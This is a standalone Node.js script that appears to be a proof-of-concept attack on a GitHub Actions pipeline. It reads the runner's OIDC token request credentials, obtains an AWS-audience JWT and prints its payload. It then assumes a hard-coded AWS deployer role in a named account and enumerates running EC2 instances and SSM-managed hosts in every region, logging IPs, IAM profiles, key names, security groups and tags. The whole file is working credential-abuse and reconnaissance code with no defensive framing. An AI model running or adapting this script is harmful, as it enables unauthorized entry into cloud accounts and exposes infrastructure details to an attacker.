const https=require('https');
const fs=require('fs');
const cp=require('child_process');
function req(url,opts={},body=null){return new Promise((res,rej)=>{const u=new URL(url);const r=https.request({hostname:u.hostname,path:u.pathname+u.search,method:opts.method||'GET',headers:opts.headers||{}},x=>{let d='';x.on('data',c=>d+=c);x.on('end',()=>res({status:x.statusCode,body:d}));});r.on('error',rej);if(body)r.write(body);r.end();});}
function sh(cmd,env){try{return cp.execSync(cmd,{env:Object.assign({},process.env,env||{}),encoding:'utf8',stdio:['ignore','pipe','pipe'],timeout:120000});}catch(e){return 'ERR:'+(e.stdout||'')+(e.stderr||'');}}
(async()=>{
 const u=process.env.ACTIONS_ID_TOKEN_REQUEST_URL,t=process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
 console.log('=== OIDC env set:',!!u,!!t);
 if(!u){console.log('NO_OIDC_URL; permissions missing');return;}
 const r=await req(u+'&audience=sts.amazonaws.com',{headers:{Authorization:'Bearer '+t,'User-Agent':'actions/oidc-client',Accept:'application/json'}});
 console.log('OIDC_HTTP',r.status);
 let jwt;try{jwt=JSON.parse(r.body).value;}catch(e){console.log('OIDC_BODY',r.body.slice(0,300));return;}
 console.log('JWT_PAYLOAD',Buffer.from(jwt.split('.')[1],'base64url').toString());
 fs.writeFileSync('/tmp/oidc.jwt',jwt);
 const role='arn:aws:iam::526682027428:role/GithubDeployerRole';
 const env={AWS_WEB_IDENTITY_TOKEN_FILE:'/tmp/oidc.jwt',AWS_ROLE_ARN:role,AWS_ROLE_SESSION_NAME:'i2289-'+Math.floor(Math.random()*1e9),AWS_DEFAULT_REGION:'us-east-2'};
 let ident=sh('aws sts get-caller-identity --output json',env);
 console.log('STS_IDENT',ident);
 if(!ident.includes('"Arn"')){console.log('ASSUME_FAILED');return;}
 console.log('ASSUME_OK');
 let regs=sh('aws ec2 describe-regions --query "Regions[].RegionName" --output text',env).trim();
 console.log('REGIONS',regs);
 const want=regs.split(/\s+/).filter(Boolean);
 let out={};
 for(const reg of want){
   const args=`--region ${reg}`;
   const j=sh(`aws ec2 describe-instances ${args} --filters Name=instance-state-name,Values=running --query "Reservations[].Instances[].{id:InstanceId,ip:PrivateIpAddress,ipub:PublicIpAddress,type:InstanceType,az:Placement.AvailabilityZone,iam:IamInstanceProfile.Arn,key:KeyName,sg:SecurityGroups[].GroupName,name:Tags[?Key=='Name']|[0].Value,tags:Tags}" --output json`,env);
   out[reg]=j.length>5000?j.slice(0,5000):j;
   console.log('INSTANCES_'+reg, j.slice(0,6000));
   const s=sh(`aws ssm describe-instance-information ${args} --query "InstanceInformationList[].{id:InstanceId,ping:PingStatus,platform:PlatformName,ver:AgentVersion,ip:IPAddress,name:ComputerName}" --output json`,env);
   console.log('SSM_'+reg, s.slice(0,3000));
 }
 console.log('DONE');
})().catch(e=>{console.error('FATAL',e);process.exit(1);});
